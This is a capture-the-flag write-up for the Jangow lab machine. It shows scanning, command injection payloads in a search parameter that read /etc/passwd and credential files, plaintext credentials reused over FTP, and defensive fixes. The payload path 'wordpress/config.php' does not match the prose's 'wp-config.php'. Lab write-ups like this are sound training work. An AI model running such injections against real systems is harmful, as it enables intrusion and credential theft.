# Jangow — CTF Writeup

**Target:** 192.168.1.96
**Result:** User flag captured.

> **AI disclosure:** AI was used to help research what kind of file
> contains WordPress database credentials, and to help organize this
> writeup from raw notes. All commands and requests below were run and
> verified by me.

---

## Executive Summary

This engagement found a web server with directory listing enabled,
exposing a path to a secondary web application. A parameter on that
application accepted raw input with no sanitization, which was
discovered and tested manually using Burp Suite rather than an automated
scanner. That let arbitrary commands run on the server, exposing system
files and a backup file containing two sets of credentials. One of those
credentials worked over FTP, where the user flag was retrieved.

**Risk: High.** Unsanitized input on a web parameter led directly to
command execution and credential disclosure.

---

## Recon

**Step 1 — Host discovery**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
```

Identified the target at `192.168.1.96`.

**Step 2 — Port scan**

```bash
nmap 192.168.1.96 -p- -sV
```

Result: two open services.

| Port | Service |
|------|---------|
| 21 | FTP (vsftpd 3.0.3) |
| 80 | HTTP (Apache 2.4.18) |

Finding FTP open alongside a website meant any credentials found later
through the web app were worth testing against FTP directly.

**Step 3 — Checking the webpage**

```
http://192.168.1.96
```

Directory listing was enabled on the server, exposing a `/site/` folder
with no need to guess the path. Inside it was a generic Bootstrap theme
site with a search feature:

```
http://192.168.1.96/site/busque.php?buscar=
```

Submitting anything through the search box returned a blank page with no
visible output, a sign worth investigating further rather than dismissing
as broken.

---

## Exploitation — Unsanitized Parameter via Burp Suite

**Step 4 — Manual testing with Burp Suite**

Rather than running an automated scanner against the `buscar` parameter,
the requests were intercepted and edited by hand in Burp Suite's Proxy
tab, one at a time, to see exactly how the server responded to each
input:

```
buscar=ls
buscar=cat /etc/passwd
buscar=cat wordpress/config.php
buscar=ls -all; cd ..; ls -all; cat .backup
```

The first entry (`ls`) confirmed the parameter's value was being run
directly as a system command rather than treated as search text. From
there, each later request built on what the one before it revealed:
`cat /etc/passwd` confirmed file read access, and once an application
called `wordpress` showed up in a directory listing, `wp-config.php`
was targeted specifically because it's the standard file WordPress
stores its database credentials in. The final `.backup` file, found by
moving up a directory and relisting, contained two account usernames
(`jangow01` and `desafio02`) and a shared password (`abygurl69`).

**Why this worked:** the application passed the `buscar` value straight
into a shell command with no validation or sanitization. Any input,
including shell metacharacters like `;`, was executed exactly as typed.

---

## Foothold — FTP

**Step 5 — Logging in with the discovered credentials**

```bash
ftp 192.168.1.96
```

Username: `jangow01`
Password: `abygurl69`

Login succeeded, confirming the credentials found through the web
exploit were reused for the FTP service as well.

**Step 6 — Finding the flag**

```
ls
ls -all
cd /home
ls
cd jangow01
ls
get user.txt
```

Starting at `/home` and working forward, rather than guessing a path,
led to `jangow01`'s directory and a `user.txt` file.

```bash
cat user.txt
```

Flag captured: `d41d8cd98f00b204e9800998ecf8427e`

---

## Key Lessons

| Mistake / gap | Correction |
|---|---|
| Relied on the walkthrough to know which files to check (`wp-config.php`, `.backup`) | Looked up independently what kind of file actually stores WordPress database credentials, rather than just copying the filename from the walkthrough without understanding why |

## Fix / Defensive Recommendations

- **Directory listing:** disable it (`Options -Indexes` in Apache) so
  internal file structure isn't exposed to anyone browsing the site.
- **Input handling:** the `buscar` parameter needed to never be passed
  to a shell. If search functionality is needed, use parameterized
  queries or an allow-listed set of safe operations, never raw command
  execution.
- **Credential hygiene:** a `.backup` file with plaintext credentials
  sitting in a web-accessible directory is a critical exposure on its
  own, regardless of the command execution bug. Credentials should never
  be stored in plaintext backup files, and the same password should
  never be reused across two different system accounts.
